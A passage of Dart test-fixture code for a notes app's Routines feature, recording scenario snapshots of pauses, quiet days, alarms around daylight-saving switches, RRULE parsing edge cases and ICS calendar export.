                  in routines.todayByNote(_europe).entries)
                key: rows(value),
            },
            'histories': [
              for (final r in routines.all())
                () {
                  final h = routines.history(r, _europe);
                  return {
                    'routine': r.id,
                    'currentStreak': h.currentStreak,
                    'longestStreak': h.longestStreak,
                    'lastSevenDays': [
                      for (final d in h.lastSevenDays)
                        [
                          '${d.day}',
                          d.done,
                          d.missed,
                          d.open,
                          d.skipped,
                          d.empty,
                        ],
                    ],
                    'thisWeek': adherence(h.thisWeek),
                    'thisMonth': adherence(h.thisMonth),
                    'entries': [
                      for (final e in h.entries)
                        [
                          e.occurrence.key,
                          e.status.name,
                          iso(e.missedAt),
                          iso(e.doneAt),
                          iso(e.skippedAt),
                          e.moved,
                        ],
                    ],
                  };
                }(),
            ],
          };
        }(),
    ],
  };
  _held = held;
  return result;
}

/// What the `routine-pauses` scenario comes to (obf-1378): the pauses
/// read, and at held moments the pause each Routine is in, the Agenda,
/// the alarm plan, the Heads-ups, the Missed Summary, what each Note asks
/// to check off, what the notifications may close, each Routine's
/// history and what Ask's `list_routines` hands out, on [_europe]. Leaves
/// the clock held as it was.
Map<String, Object?> _routinePauses(Store store) {
  final routines = Routines(store);
  String? iso(DateTime? at) => at?.toUtc().toIso8601String();
  List<Object?>? pause(RoutinePause? p) =>
      p == null ? null : [iso(p.from), p.backOn?.toString(), iso(p.ended)];
  Map<String, Object?> adherence(Adherence a) => {
    'done': a.done,
    'missed': a.missed,
    'skipped': a.skipped,
  };
  List<Object?> rows(List<AgendaRow> rows) => [
    for (final row in rows) [row.routine.id, row.occurrence.key, iso(row.done)],
  ];
  final held = _held;
  final checks = [
    // Tuesday 11:00: the pills' 08:00 began before and Re-nags, the rest
    // of the pills and the walk are paused.
    DateTime.utc(2026, 1, 6, 10),
    // Thursday 15:00, after Unpause: today's walk is there again.
    DateTime.utc(2026, 1, 8, 14),
    // Saturday 12:00: the pills run again from midnight.
    DateTime.utc(2026, 1, 10, 11),
    // The Monday after: the pauses in the histories.
    DateTime.utc(2026, 1, 12, 11),
  ];
  final result = {
    'pauses': {
      for (final MapEntry(key: id, value: found)
          in routines.pauses.byRoutine.entries)
        id: [for (final p in found) pause(p)],
    },
    'checks': [
      for (final now in checks)
        () {
          _held = now;
          final alarms = Alarms(store);
          final agenda = routines.agenda(_europe);
          final missed = alarms.missed(_europe);
          return {
            'now': now.toIso8601String(),
            'pauseOf': {
              for (final r in routines.all())
                r.id: pause(routines.pauseOf(r.id, _europe)),
            },
            'agenda': {
              'today': rows(agenda.todayRows),
              'tomorrow': rows(agenda.tomorrowRows),
            },
            'alarms': [
              for (final a in alarms.plan(_europe))
                [a.id, iso(a.at), iso(a.endsAt)],
            ],
            'headsUps': [
              for (final h in alarms.headsUps(_europe)) [h.id, iso(h.at)],
            ],
            'missed': {
              'count': missed.count,
              'nextChange': iso(missed.nextChange),
              'routines': [
                for (final m in missed.routines)
                  [
                    m.routine.id,
                    for (final o in m.missed)
                      [o.occurrence.key, iso(o.missedAt)],
                  ],
              ],
            },
            'openOf': {
              for (final note in Notes(store).all())
                note.id: [
                  for (final o in alarms.openOf(note.id, _europe))
                    [o.routine.id, o.occurrence.key, o.missed],
                ],
            },
            'recentlyDone': [
              for (final (id, o) in alarms.recentlyDone(_europe)) [id, o.key],
            ],
            'histories': [
              for (final r in routines.all())
                () {
                  final h = routines.history(r, _europe);
                  return {
                    'routine': r.id,
                    'thisWeek': adherence(h.thisWeek),
                    'thisMonth': adherence(h.thisMonth),
                    'entries': [
                      for (final e in h.entries)
                        [e.occurrence.key, e.status.name],
                    ],
                  };
                }(),
            ],
            'ask': store.askTool('list_routines', const {}, _europe).text,
          };
        }(),
    ],
  };
  _held = held;
  return result;
}

/// What the `quiet-day` scenario comes to (obf-1044): the quiet days
/// read, and at held moments the stretch now lies in, the Agenda, the
/// alarm plan, the Heads-ups, the Nudge, the Missed Summary, what each
/// Note asks to check off, what the notifications may close and each
/// Routine's history, on [_europe]. Leaves the clock held as it was.
Map<String, Object?> _quietDay(Store store) {
  final routines = Routines(store);
  String? iso(DateTime? at) => at?.toUtc().toIso8601String();
  Map<String, Object?> adherence(Adherence a) => {
    'done': a.done,
    'missed': a.missed,
    'skipped': a.skipped,
    'share': a.share,
  };
  List<Object?> rows(List<AgendaRow> rows) => [
    for (final row in rows)
      [row.routine.id, row.occurrence.key, iso(row.done), iso(row.skipped)],
  ];
  final held = _held;
  final checks = [
    // Tuesday 09:00, quiet all day: nothing rings, the Monday Stretch
    // waits for midnight.
    DateTime.utc(2026, 1, 6, 8),
    // Wednesday 09:00: Tuesday's leftovers are skipped.
    DateTime.utc(2026, 1, 7, 8),
    // Thursday 11:00, quiet until 14:00.
    DateTime.utc(2026, 1, 8, 10),
    // Thursday 15:00, after End: what is still to come rings.
    DateTime.utc(2026, 1, 8, 14),
    // The Monday after: both quiet days in the histories.
    DateTime.utc(2026, 1, 12, 11),
  ];
  final days = store.quietDays.ends;
  final result = {
    'quietDays': {
      for (final day in days.keys.toList()..sort()) '$day': iso(days[day]),
    },
    'checks': [
      for (final now in checks)
        () {
          _held = now;
          final alarms = Alarms(store);
          final agenda = routines.agenda(_europe);
          final nudge = alarms.nudge(_europe);
          final missed = alarms.missed(_europe);
          return {
            'now': now.toIso8601String(),
            'quietUntil': iso(store.quietUntil(_europe)),
            'agenda': {
              'today': rows(agenda.todayRows),
              'tomorrow': rows(agenda.tomorrowRows),
            },
            'alarms': [
              for (final a in alarms.plan(_europe))
                [
                  a.id,
                  iso(a.at),
                  a.wall == null ? null : _wall(a.wall!),
                  iso(a.endsAt),
                  iso(a.firesAfter(now)),
                  iso(a.escalatesAt),
                ],
            ],
            'headsUps': [
              for (final h in alarms.headsUps(_europe)) [h.id, iso(h.at)],
            ],
            'nudge': nudge == null
                ? null
                : {
                    'at': iso(nudge.at),
                    'since': iso(nudge.since),
                    'own': [for (final a in nudge.anchors) iso(a.due)],
                  },
            'missed': {
              'count': missed.count,
              'nextChange': iso(missed.nextChange),
              'routines': [
                for (final m in missed.routines)
                  [
                    m.routine.id,
                    for (final o in m.missed)
                      [o.occurrence.key, iso(o.missedAt)],
                  ],
              ],
            },
            'openOf': {
              for (final note in Notes(store).all())
                note.id: [
                  for (final o in alarms.openOf(note.id, _europe))
                    [o.routine.id, o.occurrence.key, o.missed],
                ],
            },
            'recentlyDone': [
              for (final (id, o) in alarms.recentlyDone(_europe)) [id, o.key],
            ],
            'histories': [
              for (final r in routines.all())
                () {
                  final h = routines.history(r, _europe);
                  return {
                    'routine': r.id,
                    'thisWeek': adherence(h.thisWeek),
                    'thisMonth': adherence(h.thisMonth),
                    'entries': [
                      for (final e in h.entries)
                        [
                          e.occurrence.key,
                          e.status.name,
                          iso(e.missedAt),
                          iso(e.doneAt),
                          iso(e.skippedAt),
                        ],
                    ],
                  };
                }(),
            ],
          };
        }(),
    ],
  };
  _held = held;
  return result;
}

/// How many alarms of each plan the fixture spells out, the soonest
/// first; the count covers them all.
const _alarmsShown = 40;

String _wall(WallMoment m) => '${m.day}T${m.time}';

/// What the Routines of [store] come to: the Routines themselves, then at
/// each held moment with this Device's settings as given, the Agenda, the
/// alarm plan, the Missed Summary and the Nudge, on [_europe].
Map<String, Object?> _alarms(Store store) {
  final routines = Routines(store);
  final ids = store.entitiesOfType(RoutineKeys.typeRoutine)..sort();
  String find(String text, {bool reminder = false}) => routines
      .all()
      .firstWhere(
        (r) => routines.note(r)?.text == text && r.isReminder == reminder,
      )
      .id;
  final medication = find('Take the pills');
  final weekend = find('Water the plants');
  final defaults = {
    'snoozes': '{}',
    'nudgeSnooze': '',
    'missedSeen': '',
    'renagMinutes': '',
    'quietHours': '',
    'quietHoursOff': '',
    'nudgeRepeatMinutes': '',
    'alarmSound': '',
  };
  final checks = <(DateTime, Map<String, String>)>[
    // Saturday 22:30 in winter time: the Nudge waits for the morning
    // after the switch.
    (
      DateTime.utc(2026, 3, 28, 21, 30),
      {
        ...defaults,
        'missedSeen': DateTime.utc(2026, 3, 26).toIso8601String(),
        'snoozes': jsonEncode({
          '$medication@2026-03-28T20:00': DateTime.utc(
            2026,
            3,
            28,
            21,
            45,
          ).toIso8601String(),
        }),
      },
    ),
    // Sunday 09:00, just after the clock jumped; never seen, Re-nag,
    // repeat and sound of this Device set, the sound named by every
    // alarm (obf-1255).
    (
      DateTime.utc(2026, 3, 29, 7),
      {
        ...defaults,
        'renagMinutes': '20',
        'nudgeRepeatMinutes': '30',
        'alarmSound': 'content://media/internal/audio/media/42',
      },
    ),
    // In the hour the clock shows twice, the first time round; the Nudge
    // snoozed, Quiet Hours of its own.
    (
      DateTime.utc(2026, 10, 25, 0, 45),
      {
        ...defaults,
        'missedSeen': DateTime.utc(2026, 10, 23, 12).toIso8601String(),
        'quietHours': '23:30-06:15',
        'nudgeSnooze':
            '${DateTime.utc(2026, 10, 24, 20).toIso8601String()} '
            '${DateTime.utc(2026, 10, 25, 2).toIso8601String()}',
      },
    ),
    // Sunday noon after the switch, Quiet Hours off, a snooze past when
    // its Occurrence is Missed.
    (
      DateTime.utc(2026, 10, 25, 12),
      {
        ...defaults,
        'missedSeen': DateTime.utc(2026, 10, 24, 12).toIso8601String(),
        'quietHoursOff': 'true',
        'snoozes': jsonEncode({
          '$weekend@2026-10-25': DateTime.utc(
            2026,
            10,
            26,
            3,
          ).toIso8601String(),
          '$medication@2026-10-25T14:00': DateTime.utc(
            2026,
            10,
            25,
            13,
            20,
          ).toIso8601String(),
        }),
      },
    ),
    // Late on the last of the month, in winter time again.
    (
      DateTime.utc(2026, 10, 31, 22, 10),
      {...defaults, 'missedSeen': DateTime.utc(2026, 10, 30).toIso8601String()},
    ),
  ];
  List<Object?> rows(List<AgendaRow> rows) => [
    for (final row in rows)
      [
        row.routine.id,
        row.occurrence.key,
        row.note?.id,
        row.done?.toUtc().toIso8601String(),
      ],
  ];
  return {
    'routines': [
      for (final id in ids)
        if (routines.byId(id) case final routine?) _routine(routine),
    ],
    'all': [for (final r in routines.all()) r.id],
    'trashed': [for (final r in routines.trashed()) r.id],
    // Each person's own Heads-ups, as read (obf-1046).
    'headsUpsOf': {for (final id in ids) id: routines.headsUps(id)},
    'ofNote': {
      for (final note in Notes(store).all())
        note.id: [for (final r in routines.ofNote(note.id)) r.id],
    },
    'checks': [
      for (final (now, local) in checks)
        () {
          _held = now;
          for (final MapEntry(:key, :value) in local.entries) {
            store.setLocalSetting(key, value);
          }
          final alarms = Alarms(store);
          final agenda = routines.agenda(_europe);
          final plan = alarms.plan(_europe);
          final missed = alarms.missed(_europe);
          final nudge = alarms.nudge(_europe);
          final headsUps = alarms.headsUps(_europe);
          final later = now.add(const Duration(hours: 3));
          return {
            'now': now.toIso8601String(),
            'local': local,
            'today': '${agenda.today}',
            'agenda': {
              'today': rows(agenda.todayRows),
              'tomorrow': rows(agenda.tomorrowRows),
            },
            'alarmCount': plan.length,
            'alarms': [
              for (final a in plan.take(_alarmsShown))
                {
                  'id': a.id,
                  'kind': a.kind.name,
                  'routine': a.routineId,
                  'occurrence': a.occurrence.key,
                  'at': a.at.toUtc().toIso8601String(),
                  'wall': a.wall == null ? null : _wall(a.wall!),
                  'renag': a.renag.inMinutes,
                  'escalation': a.escalation,
                  'escalatesAt': a.escalatesAt?.toUtc().toIso8601String(),
                  'ends': _wall(a.ends),
                  'endsAt': a.endsAt.toUtc().toIso8601String(),
                  'text': a.text,
                  'wordless': a.wordless.name,
                  'firesAfterNow': a.firesAfter(now)?.toUtc().toIso8601String(),
                  // Quiet Hours silence it unless it escalates (obf-1045).
                  'quiet': a.quiet?.toString(),
                  'silentAfterNow': switch (a.firesAfter(now)) {
                    final fires? => a.silentAt(fires, _europe),
                    null => null,
                  },
                  // This Device's sound, null for the app's own (obf-1255).
                  'sound': a.sound,
                },
            ],
            // Heads-ups before the Occurrences (obf-1046).
            'headsUpCount': headsUps.length,
            'headsUps': [
              for (final h in headsUps.take(_alarmsShown))
                {
                  'id': h.id,
                  'routine': h.routineId,
                  'occurrence': h.occurrence.key,
                  'minutes': h.minutes,
                  'at': h.at.toUtc().toIso8601String(),
                  'wall': _wall(h.wall),
                  'start': _wall(h.start),
                  'text': h.text,
                  'wordless': h.wordless.name,
                  'quiet': h.quiet?.toString(),
                  'silent': h.silentAt(_europe),
                },
            ],
            'missed': {
              'count': missed.count,
              'nextChange': missed.nextChange?.toUtc().toIso8601String(),
              'routines': [
                for (final m in missed.routines)
                  {
                    'routine': m.routine.id,
                    'note': m.note?.id,
                    'missed': [
                      for (final o in m.missed)
                        [
                          o.occurrence.key,
                          o.missedAt.toUtc().toIso8601String(),
                        ],
                    ],
                  },
              ],
            },
            'nudge': nudge == null
                ? null
                : {
                    'notes': nudge.noteIds,
                    'at': nudge.at.toUtc().toIso8601String(),
                    'since': nudge.since?.toUtc().toIso8601String(),
                    'firesAfterLater': nudge
                        .firesAfter(later, _europe)
                        .toUtc()
                        .toIso8601String(),
                  },
            'recentlyDone': [
              for (final (id, occurrence) in alarms.recentlyDone(_europe))
                [id, occurrence.key],
            ],
            // What each Note asks to check off, and what its card ticks
            // today (#215).
            'openOf': {
              for (final note in Notes(store).all())
                note.id: [
                  for (final o in alarms.openOf(note.id, _europe))
                    [o.routine.id, o.occurrence.key, o.missed],
                ],
            },
            'todayByNote': [
              for (final MapEntry(:key, :value)
                  in routines.todayByNote(_europe).entries)
                [key, rows(value)],
            ],
          };
        }(),
    ],
  };
}

/// RRULEs as read and written back, refused with their reason, or as the
/// simple editor shows them; schedules with their Occurrences; days
/// normalised; and the instants a European clock shows wall-clock times
/// at around its daylight-saving switches.
Map<String, Object?> _schedules() {
  const rules = [
    'FREQ=DAILY',
    'rrule:freq=weekly;byday=mo,we,fr',
    'FREQ=WEEKLY;BYDAY=SA,MO',
    'FREQ=MONTHLY;BYDAY=1MO,-1FR',
    'FREQ=MONTHLY;BYDAY=+2TU',
    'FREQ=MONTHLY;INTERVAL=2;BYDAY=-1FR',
    'FREQ=MONTHLY;BYDAY=5MO',
    'FREQ=MONTHLY;BYMONTHDAY=15;COUNT=10',
    'FREQ=WEEKLY;BYDAY=MO,WE;UNTIL=20261231',
    'FREQ=MONTHLY;BYMONTHDAY=13;BYDAY=FR',
    'FREQ=MONTHLY;BYMONTHDAY=-1',
    'FREQ=YEARLY;BYMONTH=2;BYMONTHDAY=29',
    'FREQ=MONTHLY;BYMONTHDAY=31',
    'FREQ=MONTHLY;INTERVAL=3;BYMONTHDAY=1,15,-1',
    'FREQ=WEEKLY;INTERVAL=2;BYDAY=TU,SA;WKST=SU',
    'FREQ=DAILY;COUNT=5',
    'FREQ=DAILY;UNTIL=20260110T120000Z',
    'FREQ=DAILY;UNTIL=20260105',
    'FREQ=DAILY;BYHOUR=20,8;BYMINUTE=30,0',
    'FREQ=DAILY;BYMINUTE=15',
    'FREQ=YEARLY;BYDAY=1MO',
    'FREQ=YEARLY;BYDAY=-1SU;BYMONTH=10,3',
    'FREQ=DAILY;BYDAY=SA,SU;BYMONTH=6,7,8',
    'FREQ=YEARLY',
    'FREQ=MONTHLY',
    'FREQ=WEEKLY;BYDAY=SU;BYMONTH=12',
    'FREQ=DAILY;INTERVAL=+3',
    'FREQ=DAILY;BYSECOND=0',
    'FREQ=DAILY;;INTERVAL=2;',
    '',
    'RRULE:',
    'FREQ',
    'FREQ=DAILY;FREQ=WEEKLY',
    'FREQ=DAILY;BYSETPOS=1',
    'INTERVAL=2',
    'FREQ=HOURLY',
    'FREQ=WEEKLY;BYDAY=1MO',
    'FREQ=MONTHLY;BYDAY=0MO',
    'FREQ=MONTHLY;BYDAY=54MO',
    'FREQ=MONTHLY;BYDAY=XX',
    'FREQ=MONTHLY;BYDAY=+MO',
    'FREQ=MONTHLY;BYDAY=',
    'FREQ=MONTHLY;BYMONTHDAY=0',
    'FREQ=MONTHLY;BYMONTHDAY=-0',
    'FREQ=MONTHLY;BYMONTHDAY=32',
    'FREQ=WEEKLY;BYMONTHDAY=3',
    'FREQ=DAILY;BYSECOND=5',
    'FREQ=DAILY;COUNT=2;UNTIL=20260101',
    'FREQ=DAILY;WKST=XY',
    'FREQ=DAILY;INTERVAL=0',
    'FREQ=DAILY;BYMONTH=13',
    'FREQ=DAILY;BYHOUR=24',
    'FREQ=DAILY;BYMINUTE=60',
    'FREQ=DAILY;COUNT=0',
    'FREQ=DAILY;UNTIL=20260230',
    'FREQ=DAILY;UNTIL=20260101T250000',
    'FREQ=DAILY;UNTIL=2026',
    'FREQ=DAILY;INTERVAL=two',
  ];
  Map<String, Object?>? simple(SimpleRepeat? simple) => simple == null
      ? null
      : {
          'kind': simple.kind.name,
          'every': simple.every,
          'unit': simple.unit.name,
          'weekdays': simple.weekdays.toList()..sort(),
          'monthDay': simple.monthDay,
          'nth': simple.nth?.toString(),
          'end': simple.end.name,
          'count': simple.count,
          'until': simple.until?.toString(),
          'rule': simple.toRule()?.format(),
        };
  final schedules =
      <(Day start, List<ClockTime> times, String? rule, Day from, Day to)>[
        (
          Day(2026, 1, 1),
          [_at(8), _at(20)],
          'FREQ=DAILY',
          Day(2026, 1, 1),
          Day(2026, 1, 4),
        ),
        (
          Day(2026, 1, 1),
          [],
          'FREQ=DAILY;INTERVAL=3',
          Day(2026, 1, 5),
          Day(2026, 1, 20),
        ),
        (
          Day(2026, 1, 31),
          [_at(9)],
          'FREQ=MONTHLY',
          Day(2026, 1, 1),
          Day(2026, 12, 31),
        ),
        (
          Day(2026, 1, 31),
          [_at(9)],
          'FREQ=MONTHLY;BYMONTHDAY=-1',
          Day(2026, 1, 1),
          Day(2026, 6, 30),
        ),
        (
          Day(2024, 2, 29),
          [],
          'FREQ=YEARLY',
          Day(2024, 1, 1),
          Day(2033, 12, 31),
        ),
        (
          Day(2026, 1, 1),
          [_at(7, 30)],
          'FREQ=WEEKLY;INTERVAL=2;BYDAY=TU,SA;WKST=SU',
          Day(2026, 1, 1),
          Day(2026, 2, 28),
        ),
        (
          Day(2026, 1, 1),
          [_at(7, 30)],
          'FREQ=WEEKLY;INTERVAL=2;BYDAY=TU,SA',
          Day(2026, 1, 1),
          Day(2026, 2, 28),
        ),
        (
          Day(2026, 1, 1),
          [],
          'FREQ=MONTHLY;BYDAY=1MO,-1FR',
          Day(2026, 1, 1),
          Day(2026, 5, 31),
        ),
        (
          Day(2026, 1, 1),
          [_at(9)],
          'FREQ=MONTHLY;INTERVAL=2;UNTIL=20261231;BYDAY=-1FR',
          Day(2026, 1, 1),
          Day(2027, 3, 31),
        ),
        (
          Day(2026, 1, 20),
          [],
          'FREQ=MONTHLY;COUNT=4;BYMONTHDAY=15',
          Day(2026, 1, 1),
          Day(2026, 12, 31),
        ),
        (
          Day(2026, 1, 1),
          [],
          'FREQ=YEARLY;BYDAY=-1SU;BYMONTH=10,3',
          Day(2026, 1, 1),
          Day(2028, 12, 31),
        ),
        (
          Day(2026, 1, 1),
          [],
          'FREQ=YEARLY;BYDAY=1MO',
          Day(2025, 1, 1),
          Day(2029, 12, 31),
        ),
        (
          Day(2026, 1, 1),
          [_at(8), _at(12)],
          'FREQ=DAILY;COUNT=5',
          Day(2026, 1, 2),
          Day(2026, 1, 31),
        ),
        (
          Day(2026, 1, 1),
          [_at(8), _at(12)],
          'FREQ=DAILY;UNTIL=20260103T100000',
          Day(2026, 1, 1),
          Day(2026, 1, 31),
        ),
        (
          Day(2026, 1, 1),
          [_at(8)],
          'FREQ=DAILY;UNTIL=20260105',
          Day(2025, 12, 1),
          Day(2026, 1, 31),
        ),
        (
          Day(2026, 1, 1),
          [_at(6)],
          'FREQ=DAILY;BYHOUR=20,8;BYMINUTE=30,0',
          Day(2026, 1, 1),
          Day(2026, 1, 2),
        ),
        (
          Day(2026, 1, 1),
          [],
          'FREQ=DAILY;BYDAY=SA,SU;BYMONTH=6,7',
          Day(2026, 1, 1),
          Day(2026, 7, 31),
        ),
        (
          Day(2026, 1, 1),
          [],
          'FREQ=MONTHLY;INTERVAL=3;BYMONTHDAY=1,15,-1',
          Day(2026, 1, 1),
          Day(2026, 12, 31),
        ),
        (
          Day(2026, 3, 15),
          [],
          'FREQ=YEARLY;BYMONTHDAY=15',
          Day(2026, 1, 1),
          Day(2026, 12, 31),
        ),
        (
          Day(2026, 1, 1),
          [],
          'FREQ=WEEKLY;BYDAY=SU;BYMONTH=12',
          Day(2026, 1, 1),
          Day(2027, 12, 31),
        ),
        (
          Day(2026, 10, 25),
          [_at(2, 30)],
          null,
          Day(2026, 10, 1),
          Day(2026, 10, 31),
        ),
        (Day(2026, 10, 25), [], null, Day(2026, 10, 26), Day(2026, 10, 31)),
        (
          Day(2026, 1, 1),
          [_at(8)],
          'FREQ=DAILY',
          Day(2026, 3, 10),
          Day(2026, 3, 12),
        ),
      ];
  final dstDays = [
    Day(2026, 3, 28),
    Day(2026, 3, 29),
    Day(2026, 3, 30),
    Day(2026, 10, 24),
    Day(2026, 10, 25),
    Day(2026, 10, 26),
    Day(2027, 3, 28),
    Day(2027, 10, 31),
  ];
  final dstTimes = [
    _at(0),
    _at(0, 30),
    _at(1, 59),
    _at(2),
    _at(2, 30),
    _at(2, 59),
    _at(3),
    _at(3, 30),
    _at(8),
    _at(23, 59),
  ];
  final quiet = [
    (QuietHours(_at(22), _at(8)), DateTime.utc(2026, 3, 28, 21, 30)),
    (QuietHours(_at(22), _at(8)), DateTime.utc(2026, 3, 28, 23, 30)),
    (QuietHours(_at(22), _at(8)), DateTime.utc(2026, 3, 29, 6, 30)),
    (QuietHours(_at(22), _at(8)), DateTime.utc(2026, 10, 25, 1, 30)),
    (QuietHours(_at(1), _at(3)), DateTime.utc(2026, 3, 29, 0, 30)),
    (QuietHours(_at(1), _at(3)), DateTime.utc(2026, 10, 25, 0, 30)),
    (QuietHours(_at(13), _at(14)), DateTime.utc(2026, 6, 1, 11, 30)),
    (QuietHours(_at(8), _at(8)), DateTime.utc(2026, 6, 1, 6)),
  ];
  return {
    'rules': [
      for (final text in rules)
        () {
          try {
            final rule = Recurrence.parse(text);
            return {
              'text': text,
              'format': rule.format(),
              'times': rule.times?.map((t) => '$t').toList(),
              'simple': simple(SimpleRepeat.of(rule, Day(2026, 1, 1))),
            };
          } on FormatException catch (e) {
            return {'text': text, 'error': e.message, 'source': '${e.source}'};
          }
        }(),
    ],
    'simpleOnce': simple(SimpleRepeat.of(null, Day(2026, 1, 1))),
    'schedules': [
      for (final (start, times, rule, from, to) in schedules)
        () {
          final schedule = Schedule(
            start: start,
            times: times,
            rule: rule == null ? null : Recurrence.parse(rule),
          );
          return {
            'start': '$start',
            'times': [for (final t in times) '$t'],
            'rule': rule,
            'from': '$from',
            'to': '$to',
            'dayTimes': [for (final t in schedule.dayTimes) '$t'],
            'between': [for (final o in schedule.between(from, to)) o.key],
            'next': [for (final o in schedule.next(from, 8)) o.key],
          };
        }(),
    ],
    'days': [
      for (final [y, m, d] in [
        [2026, 1, 32],
        [2026, 13, 1],
        [2026, 0, 0],
        [2024, 2, 30],
        [2026, -1, 15],
        [2025, 24, 31],
        [2026, 2, 29],
        [2000, 2, 29],
        [1900, 2, 29],
        [2026, 12, 31],
      ])
        {
          'in': [y, m, d],
          'day': '${Day(y, m, d)}',
          'weekday': Day(y, m, d).weekday,
        },
    ],
    'instants': [
      for (final day in dstDays)
        for (final time in dstTimes)
          [
            '$day',
            '$time',
            instantOf(day, time, _europe).toUtc().toIso8601String(),
          ],
    ],
    'quiet': [
      for (final (hours, instant) in quiet)
        [
          '$hours',
          instant.toIso8601String(),
          hours.defer(instant, _europe).toUtc().toIso8601String(),
        ],
    ],
  };
}

/// Routines and Reminders as calendar files at a held stamp: weekly,
/// monthly and yearly Routines, ends by COUNT and UNTIL, times from
/// BYHOUR, one that never happens, timed and all-day Reminders, and
/// titles with commas, semicolons, line breaks, non-ASCII and lines
/// long enough to fold; the export of all of them and each shared on
/// its own. Then the list of all of them by name, and names as typed.
Map<String, Object?> _ics() {
  final stamp = DateTime.utc(2026, 10, 24, 7, 5, 9, 250);
  final routines =
      <
        (String id, Day start, List<ClockTime> times, String? rule, String text)
      >[
        (
          'routine:weekly',
          Day(2026, 10, 24),
          [_at(7, 30)],
          'FREQ=WEEKLY;BYDAY=MO,TH',
          'Bins, recycling; paper\nput out by 7, not later',
        ),
        (
          'routine:monthly',
          Day(2026, 10, 24),
          [_at(18), _at(9, 15)],
          'FREQ=MONTHLY;BYDAY=-1FR',
          'Miete überweisen – Konto prüfen ✓ 💶',
        ),
        (
          'routine:yearly',
          Day(2027, 3, 14),
          [],
          'FREQ=YEARLY',
          'Omas Geburtstag 🎂',
        ),
        (
          'routine:count',
          Day(2026, 10, 24),
          [_at(8), _at(20)],
          'FREQ=DAILY;COUNT=7',
          'Antibiotics',
        ),
        (
          'routine:cutoff',
          Day(2026, 10, 24),
          [_at(8), _at(20)],
          'FREQ=DAILY;COUNT=1',
          'Once really',
        ),
        (
          'routine:until',
          Day(2026, 10, 24),
          [_at(17)],
          'FREQ=WEEKLY;INTERVAL=2;BYDAY=TU;UNTIL=20261231;WKST=SU',
          'Physio',
        ),
        (
          'routine:allday-until',
          Day(2026, 10, 24),
          [],
          'FREQ=MONTHLY;BYMONTHDAY=-1;UNTIL=20270630T120000Z',
          'Water meter',
        ),
        (
          'routine:byhour',
          Day(2026, 10, 24),
          [],
          'FREQ=DAILY;BYHOUR=20,8;BYMINUTE=30',
          'Pills',
        ),
        (
          'routine:never',
          Day(2026, 10, 24),
          [_at(8)],
          'FREQ=DAILY;UNTIL=20261001',
          'Gone',
        ),
        (
          'routine:dentist',
          Day(2026, 11, 3),
          [_at(14, 30)],
          null,
          'Dentist, Dr. Müller; bring the card\\ and the letter',
        ),
        (
          'routine:party',
          Day(2026, 12, 31),
          [],
          null,
          '﻿  Silvester \r\nParty\rwith a lone CR\n\n  ',
        ),
        (
          'routine:long',
          Day(2026, 10, 25),
          [_at(6, 5)],
          'FREQ=DAILY;INTERVAL=3',
          '${'Medikament für Oma ü 💊, ' * 8}Ende',
        ),
        ('routine:exact', Day(2026, 10, 25), [_at(6, 5)], null, 'x' * 67),
        ('routine:blank', Day(2026, 10, 26), [], null, '   '),
      ];
  final built = [
    for (final (id, start, times, rule, text) in routines)
      (
        Routine(
          id: id,
          noteId: 'note:$id',
          schedule: Schedule(
            start: start,
            times: times,
            rule: rule == null ? null : Recurrence.parse(rule),
          ),
        ),
        text,
      ),
  ];
  final texts = {for (final (r, text) in built) r.id: text};
  String textOf(Routine r) => texts[r.id] ?? '';
  final all = [for (final (r, _) in built) r];
  final names = <(String, String)>[
    ('routine:b', 'Pills'),
    ('routine:a', 'pills'),
    ('routine:c', 'PILLS'),
    ('routine:d', '  Zebra'),
    ('routine:e', 'Mango\nAardvark'),
    ('routine:f', '\r\n Kiwi '),
    ('routine:g', 'Ärzte'),
    ('routine:h', 'zoo'),
    ('routine:i', 'Arzt'),
    ('routine:j', 'İstanbul'),
    ('routine:k', 'istanbul'),
    ('routine:l', 'ΣΑΣ'),
    ('routine:m', 'σας'),
    ('routine:n', '﻿Apfel'),
    ('routine:o', 'Straße'),
    ('routine:p', 'STRASSE'),
    ('routine:q', 'ẞ'),
    ('routine:r', '🍎 Apple'),
    ('routine:s', 'Ａ wide'),
    ('routine:t', ''),
    ('routine:u', 'Ωmega'),
    ('routine:v', 'Line\rbreak'),
  ];
  final named = {for (final (id, name) in names) id: name};
  final listed = [
    for (final (id, _) in names)
      Routine(
        id: id,
        noteId: 'note:$id',
        schedule: Schedule(start: Day(2026, 1, 1)),
      ),
  ];
  return {
    'stamp': stamp.toIso8601String(),
    'routines': [
      for (final (id, start, times, rule, text) in routines)
        {
          'id': id,
          'start': '$start',
          'times': [for (final t in times) '$t'],
          'rule': rule,
          'text': text,
        },
    ],
    'files': [
      {
        'routines': [for (final r in all) r.id],
        'ics': routinesIcs(all, textOf, stamp: stamp),
      },
      for (final r in all)
        {
          'routines': [r.id],
          'ics': routinesIcs([r], textOf, stamp: stamp),
        },
    ],
    'byName': [for (final r in routinesByName(all, textOf)) r.id],
    'names': [
      for (final (id, name) in names) [id, name],
    ],
    'namesByName': [
      for (final r in routinesByName(listed, (r) => named[r.id] ?? '')) r.id,
    ],
  };
}

/// What the Imports of the `import` scenario came to.
var _imported = <ImportSummary>[];

/// What the `import` scenario found of earlier Imports (obf-1078).
var _earlier = <EarlierImport?>[];

/// Where the app picked the folder the `import` scenario fills in, and
/// another one.
const _importFrom = 'content://tree/primary%3ANotes';
const _importOther = 'content://tree/primary%3AOther';

/// What the `features` scenario read after each of its steps.
final _featureReads = <Map<String, Object>>[];

/// What the `area-order` scenario read after each of its steps.
final _areaOrderReads = <Map<String, Object>>[];

/// What the `added-grammars` scenario read after each of its steps.
final _addedGrammarReads = <Map<String, Object>>[];

/// What the `hidden-from-ai` scenario read after each of its steps.
final _hiddenFromAiReads = <Map<String, Object>>[];

/// What the `hidden-from-ai` scenario had refused, at which length of
/// its log.
final _hiddenFromAiRefusals = <Map<String, Object>>[];

/// What the `area-order-shown` scenario read after each of its steps.
final _areaOrderShownReads = <Map<String, Object>>[];

/// What the `favourites` scenario read after each of its steps.
final _favouriteReads = <Map<String, Object>>[];

/// The ids of the `favourites` scenario its later reads name.
final _favouriteIds = <String, String>{};

/// The ids of the `favourites` scenario each read asks about.
final _favouriteWatched = <String>[];

/// vCard files as phones and address books write them (obf-1242): a
/// vCard 2.1 file of Android with Quoted-Printable values, bare types, a
/// soft line break, a picture in Base64 and a card naming nobody; a 3.0
/// file of Google with labels of Apple's `X-ABLabel`, escapes and a
/// birthday without its year; a 4.0 file with Apple's year left out, a
/// quoted TYPE, a `tel:` number, a PNG as a `data:` address and a long
/// note, and a card named by its company with a day there is not and a
/// picture that is only a link.
const _vcardSamples = [
  (
